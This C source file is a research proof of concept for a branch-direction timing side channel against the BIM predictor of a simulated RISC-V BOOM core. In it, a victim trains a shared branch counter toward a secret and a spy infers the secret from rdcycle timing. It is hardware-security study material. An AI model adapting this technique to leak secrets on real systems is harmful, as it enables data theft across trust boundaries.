// BRAD-v1 (BRAnch Direction) side-channel attack -- BIM table, NLP-backed.
//
// Target: the 2-bit saturating counter in the BIM (Bi-Modal) table that
// predicts the DIRECTION of a conditional branch, as opposed to PINK's BTB
// target-address channel. Unlike PINK's "last target wins" BTB slot, a
// saturating counter needs a few CONSISTENT training calls before it
// settles into a stable strongly-taken / strongly-not-taken state -- one
// training call only nudges the counter one step, it doesn't guarantee it
// has saturated. Mechanism follows the description in Chavda, "Side-Channel
// Attacks in RISC-V BOOM Front-End," VT thesis, 2023, Ch.5 -- original
// implementation, not copied from the thesis's prototype figure.
//
// Threat model: same-privilege-level covert channel (victim and spy are two
// call sites in one U-mode binary) -- see PROJECT_NOTES.md S4.4 on the open
// question of attempting a true cross-privilege split instead.
//
// Config: this file targets the BIM table with the 1-level predictor (NLP)
// as the backing predictor -- run against SmallBoomV3NLPOnlyConfig (BIM+BTB
// only, no TAGE). Per Chavda's Table 9.1, this SAME file is expected to FAIL
// against plain SmallBoomV3Config, because TAGE sits after BIM in the
// default chain and overrides its prediction once TAGE's own counters are
// warm -- that pass/fail contrast across configs is the "vary a
// configuration" comparison the assignment asks for (see BRAD-v2, which
// keeps working under TAGE because it needs more training rounds and reads
// the channel differently; see PROJECT_NOTES.md S2).
//
// Build:
//   riscv64-unknown-elf-gcc -O0 -std=gnu99 -fno-common -fno-builtin-printf \
//     -march=rv64imafd -mabi=lp64d -mcmodel=medany \
//     -specs=htif_nano.specs \
//     -static -T ~/chipyard/tests/htif.ld -Wl,--wrap=atexit \
//     brad_v1.c ~/chipyard/tests/atexit-workaround.c -o brad_v1.riscv
//
// Run:
//   cd ~/chipyard/sims/verilator
//   make CONFIG=SmallBoomV3NLPOnlyConfig run-binary BINARY=/path/to/brad_v1.riscv   # expect: SUCCEEDS
//   make CONFIG=SmallBoomV3Config        run-binary BINARY=/path/to/brad_v1.riscv   # expect: FAILS (TAGE wins)
//
// NOTE (per PROJECT_NOTES.md S4.3): Chavda reports BRAD-v1 is NOT reliable
// on Verilator (timing inaccuracy in the simulator) -- treat a Verilator-only
// run as a correctness sanity check (does the binary run and exit cleanly,
// is there *any* signal), not as a trustworthy final result. FPGA is the
// path Chavda used for a trustworthy number; caveat this in the report if
// FPGA access isn't available.

#include <stdint.h>
#include <stdio.h>

#define ATTACK_ROUNDS  1000   // total rounds; split evenly between the two guesses
#define TRAIN_ROUNDS   2      // calls needed to saturate a 2-bit counter from its
                              // weak state into a stable strong state -- see
                              // PROJECT_NOTES.md S2 table ("2 calls").

// The secret: which direction the victim's branch takes. In a real attack
// this is attacker-unknown; fixed here so we can check the spy's inferred
// guess against ground truth.
static volatile uint8_t secret_dir = 1;

static volatile uint32_t sink;

static inline uint64_t rdcycle(void) {
    uint64_t c;
    asm volatile ("rdcycle %0" : "=r"(c));
    return c;
}

// THE SHARED CONDITIONAL BRANCH SITE.
// Both victim and spy call this function with a direction bit; the single
// static conditional branch inside is the one BIM entry both parties
// contend over. Both sides of the branch do the same amount of visible
// work (one add, different constant) so the measured timing difference
// comes from misprediction-recovery cost, not from one side of the branch
// doing more architectural work than the other.
// Mark noinline so the compiler can't give victim and spy separate copies
// of the branch (which would defeat the whole collision).
__attribute__((noinline))
static void shared_branch(int taken) {
    if (taken) {
        sink += 1;
    } else {
        sink += 2;
    }
}

// Victim: repeatedly takes the branch in the secret's direction. Several
// consecutive calls are needed to drive the BIM's 2-bit saturating counter
// from a weak state into a stable strong state before the probe -- a single
// call only nudges it one step and may not be enough to flip the predicted
// direction yet.
static inline void victim_train(void) {
    for (int i = 0; i < TRAIN_ROUNDS; i++) {
        shared_branch(secret_dir);
    }
}

// Spy: takes the branch in a known guessed direction, timed. If the guess
// matches the direction the BIM counter is currently saturated toward, the
// branch predicts correctly (fast); if not, the core mispredicts and pays a
// pipeline-flush penalty (slow). Measuring which guess is consistently fast
// reveals secret_dir.
static inline uint64_t spy_probe(int guess) {
    uint64_t t0 = rdcycle();
    shared_branch(guess);
    uint64_t t1 = rdcycle();
    return t1 - t0;
}

int main(void) {
    uint64_t match_total = 0, mismatch_total = 0;
    int match_count = 0, mismatch_count = 0;

    for (int round = 0; round < ATTACK_ROUNDS; round++) {

        // --- Stage 1: victim saturates the shared BIM counter toward
        // secret_dir (TRAIN_ROUNDS consecutive calls).
        victim_train();

        // --- Stage 2: spy probes with ONE guess this round (alternating
        // guesses across rounds, not within a round, so the second probe
        // doesn't immediately overwrite the state the first probe just
        // read -- same discipline as PINK's spy_probe loop).
        int guess = round % 2;
        uint64_t t = spy_probe(guess);

        // We know secret_dir here only to LABEL the result for validation;
        // a real attacker wouldn't know it and would instead compare the
        // aggregate timing across many guess=0 trials vs many guess=1
        // trials to see which guess is systematically faster.
        if (guess == secret_dir) {
            match_total += t; match_count++;
        } else {
            mismatch_total += t; mismatch_count++;
        }
    }

    printf("secret_dir = %d\n", secret_dir);
    printf("guess MATCHED secret:    n=%d avg=%lu cycles  (expect: fast / predicted)\n",
           match_count, match_count ? (unsigned long)(match_total / match_count) : 0);
    printf("guess MISMATCHED secret: n=%d avg=%lu cycles  (expect: slow / mispredicted)\n",
           mismatch_count, mismatch_count ? (unsigned long)(mismatch_total / mismatch_count) : 0);
    printf("sink (ignore, prevents dead-code elim): %u\n", sink);

    return 0;
}
